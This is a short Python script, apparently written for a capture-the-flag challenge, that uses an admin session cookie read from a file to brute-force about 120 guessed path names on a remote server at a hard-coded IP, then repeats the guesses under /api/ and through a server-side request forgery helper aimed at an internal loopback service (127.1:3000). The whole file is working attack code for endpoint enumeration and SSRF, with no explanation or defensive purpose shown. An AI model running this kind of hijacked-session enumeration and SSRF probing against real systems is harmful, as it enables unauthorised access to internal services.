import sys,time,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
names=["crew","the-crew","oncall-crew","on-call-crew","crew-room","crewroom","the-crew-room","ops-crew","noc-crew","incident-crew","crew-console","storm","storms","the-storm","lights","the-lights","lights-on","keep-the-lights-on","keep-lights-on","seams","the-seams","seam","inward","the-inward","inside","door","doors","the-door","open-door","opendoor","flag-room","flag-room-the","the-flag-room","flaghouse","flag-house","platform","platform-admin","platform-console","platform-control","platform-room","platform-team","platform-ops","platform-operations","platform-backoffice","sre","sre-room","sre-console","site-reliability","reliability","reliability-room","infra","infrastructure","infra-room","infra-console","maintainers","maintainers-room","core-team","coreteam","engineering","engineering-room","engineers","dev-team","developers","admin-tools","internal-tools","internal-console","ops-tools","oncall-room","on-call-room","oncall-console","release-room","release-console","deploy-room","deployment-room","build-room","build-console","ship-room","shipit","ship-it","vote","votes","voting","voting-room","ballot","ballots","ballot-room","poll","polls","elect","election","veto","override","ratify","ratification","endorse","endorsement","sanction","signoff","sign-off","greenlight","green-light","go-ahead","goahead","authorize","authorization","incident-channel","bridge-line","conference-bridge","incident-bridge"]
def eget(p):
    req=urllib.request.Request("http://20.207.193.56:8796"+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
print("edge",len(names),flush=True)
for n in names:
    st,b=eget("/"+n)
    if st!=404 and b"404 Not Found" not in b and st!=-1:
        print("EDGE HIT",n,st,len(b),b[:200],flush=True)
    time.sleep(0.42)
print("edge-api",flush=True)
for n in names:
    st,b=eget("/api/"+n)
    if st!=404 and b"404 Not Found" not in b and st!=-1:
        print("EDGE API HIT",n,st,len(b),b[:200],flush=True)
    time.sleep(0.42)
print("ssrf",flush=True)
for n in names:
    st,b=probe("http://127.1:3000/"+n, OP)
    if st!=-1 and '"status":404' not in b:
        print("SSRF HIT",n,st,b[:200],flush=True)
    time.sleep(0.42)
print("DONE")
